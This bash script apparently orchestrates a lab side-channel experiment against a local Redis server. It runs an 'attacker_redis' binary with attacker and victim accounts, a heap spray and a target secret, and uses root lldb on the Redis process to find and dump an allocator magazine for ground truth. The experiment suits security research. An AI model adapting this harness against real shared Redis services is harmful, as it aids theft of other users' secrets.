#!/bin/bash
# Orchestrate attacker_redis + lldb-based magazine attribution.
# Args: <port> <secret_hex> <scan_lo> <scan_hi>
set -u
PORT=${1:-6392}
SECRET=${2:-0x00001234}
LO=${3:-0x04}
HI=${4:-0x04}

CLI=/tmp/redis-stack-install/bin/redis-cli
[ -x "$CLI" ] || CLI=$(which redis-cli)
REDIS_PID=$(pgrep -f "redis-server.*$PORT" | head -1)
if [ -z "$REDIS_PID" ]; then echo "redis not running on $PORT"; exit 1; fi
echo "REDIS_PID=$REDIS_PID"

MAG_FILE=/tmp/wkdm_magazine.txt
LOG=/tmp/attacker.log
LLDB_LOG=/tmp/lldb.log
rm -f "$MAG_FILE"

"$CLI" -p "$PORT" FLUSHALL >/dev/null

WKDM_ATTACKER_USER=attacker WKDM_ATTACKER_PASS=atkpass \
WKDM_VICTIM_USER=victim WKDM_VICTIM_PASS=victimpass \
WKDM_PRE_SPRAY=20000 \
WKDM_PRE_EVICT_TARGET=${WKDM_PRE_EVICT_TARGET:-5} \
WKDM_MAGAZINE_FILE="$MAG_FILE" \
./build/attacker_redis "$PORT" "$REDIS_PID" "$SECRET" "$LO" "$HI" \
  > "$LOG" 2>&1 &
ATK=$!
echo "ATTACKER_PID=$ATK"

MARKER=""
for i in $(seq 1 120); do
  if grep -q "MARKER=" "$LOG" 2>/dev/null; then
    MARKER=$(grep "MARKER=" "$LOG" | head -1 | sed 's/.*MARKER=//')
    break
  fi
  if ! kill -0 $ATK 2>/dev/null; then
    echo "attacker died early; last log:"
    tail -40 "$LOG"
    exit 1
  fi
  sleep 1
done
if [ -z "$MARKER" ]; then
  echo "timed out waiting for MARKER"
  tail -40 "$LOG"
  kill $ATK 2>/dev/null
  exit 1
fi
echo "MARKER=$MARKER"

SCAN_PY=$(cd "$(dirname "$0")" && pwd)/scan_marker.py
DUMP_PY=$(cd "$(dirname "$0")" && pwd)/dump_magazine.py
DUMP_DIR=${WKDM_DUMP_DIR:-}
echo "Running lldb scan + dump against PID $REDIS_PID with marker '$MARKER'..."

LLDB_CMDS=( -o "command script import $SCAN_PY" -o "scan_marker $MARKER" )
if [ -n "$DUMP_DIR" ]; then
  rm -rf "$DUMP_DIR"; mkdir -p "$DUMP_DIR"
  LLDB_CMDS+=( -o "command script import $DUMP_PY" )
fi
LLDB_CMDS+=( -o "detach" -o "quit" )

sudo -n lldb -p "$REDIS_PID" -b "${LLDB_CMDS[@]}" 2>&1 | tee "$LLDB_LOG"

MAG=$(grep -E "^PROBE_MAGAZINE 0x" "$LLDB_LOG" | head -1 | awk '{print $2}')
if [ -z "$MAG" ]; then
  echo "no PROBE_MAGAZINE found in lldb output"
  kill $ATK 2>/dev/null
  exit 1
fi
echo "PROBE_MAGAZINE=$MAG"

# If dump_magazine was loaded, do the per-chunk dump now (separate lldb
# invocation so we can pass MAG as an arg).
if [ -n "$DUMP_DIR" ]; then
  echo "Dumping magazine $MAG to $DUMP_DIR ..."
  sudo -n lldb -p "$REDIS_PID" -b \
    -o "command script import $DUMP_PY" \
    -o "dump_magazine $MAG $DUMP_DIR $MARKER" \
    -o "detach" \
    -o "quit" 2>&1 | tee -a "$LLDB_LOG"
fi

echo "$MAG" > "$MAG_FILE"
echo "wrote $MAG to $MAG_FILE; waiting for attacker to continue..."
wait $ATK
EXIT=$?
echo "attacker exit=$EXIT"
echo "=== last 80 log lines ==="
tail -80 "$LOG"
exit $EXIT
